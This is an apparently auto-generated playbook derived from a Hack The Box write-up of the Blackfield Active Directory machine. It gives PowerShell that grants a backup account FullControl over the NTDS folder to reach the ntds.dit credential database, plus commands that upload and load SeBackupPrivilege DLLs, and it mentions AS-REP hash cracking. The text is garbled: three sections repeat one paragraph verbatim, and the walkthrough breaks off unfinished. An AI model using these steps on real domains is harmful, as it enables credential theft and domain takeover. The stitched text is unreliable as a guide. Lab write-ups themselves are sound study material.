# Write up Blackfield

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E2BBED68C85AAA3D`
> Repository: Hackplayers/hackthebox-writeups
> Original path: machines/Blackfield/IceL0rd-Blackfield.pdf
> Source: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Blackfield/IceL0rd-Blackfield.pdf
> License: GPL
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** 

## Description

What we can do is changing file permission of the file ntds.dit (which contain administrator hash). $user="blackfield.local\svc_backup" $folder="C:\windows\ntds" $acl = Get-Acl $folder $rule = new-object System.Security.AccessControl.FileSystemAccessRUle $user, "FullControl", "ContainerInherit,ObjectInherit", "None", "Allow" $acl.AddAccessRule($rule) Set-Acl -Path $folder -AclObject $acl

## Concept

What we can do is changing file permission of the file ntds.dit (which contain administrator hash). $user="blackfield.local\svc_backup" $folder="C:\windows\ntds" $acl = Get-Acl $folder $rule = new-object System.Security.AccessControl.FileSystemAccessRUle $user, "FullControl", "ContainerInherit,ObjectInherit", "None", "Allow" $acl.AddAccessRule($rule) Set-Acl -Path $folder -AclObject $acl

## Objective

What we can do is changing file permission of the file ntds.dit (which contain administrator hash). $user="blackfield.local\svc_backup" $folder="C:\windows\ntds" $acl = Get-Acl $folder $rule = new-object System.Security.AccessControl.FileSystemAccessRUle $user, "FullControl", "ContainerInherit,ObjectInherit", "None", "Allow" $acl.AddAccessRule($rule) Set-Acl -Path $folder -AclObject $acl

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Post-Exploitation
- Exploiting the SeBackupPrivilege token

## Tools

nmap, python, file, john, smbclient, evil-winrm

## Phases

### exploitation: Exploitation

After some enumeration of the services which are running I determined that we couldn’t use any of this service for further enumeration. Because this is an Active Directory machine I looked for common Active Directory exploitation vectors. Resource: https://www.tarlogic.com/en/blog/how-to-attack-kerberos/ We know SMB is enabled, so we can check with common usernames, if one of those usernames pre-auth is enabled for one of the users so we can intercept the hash and crack it.

### exploitation: Post-Exploitation

By enumerating the token, we can see that SeBackupPrivilege token is enabled.

### privilege_escalation: Exploiting the SeBackupPrivilege token

First, we need to download the 2 dll, (see resource) and put on the system. upload /tmp/Blackfield/exploitation/SeBackupPrivilegeUtils.dll upload /tmp/Blackfield/exploitation/SeBackupPrivilegeCmdLets.dll Now we need to import those 2 DLL’s and enable the token. Import-Module .\SeBackupPrivilegeUtils.dll Import-Module .\SeBackupPrivilegeCmdLets.dll Set-SeBackupPrivilege Get-SeBackupPrivilege But we can’t copy the root flag, and read it.

## Source

- Repository: `Hackplayers/hackthebox-writeups`
- Path: `machines/Blackfield/IceL0rd-Blackfield.pdf`
- Commit: `6c1bba2965dc180fdb7d2287ff8e48780c565aa4`
- URL: https://github.com/Hackplayers/hackthebox-writeups/blob/6c1bba2965dc180fdb7d2287ff8e48780c565aa4/machines/Blackfield/IceL0rd-Blackfield.pdf

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
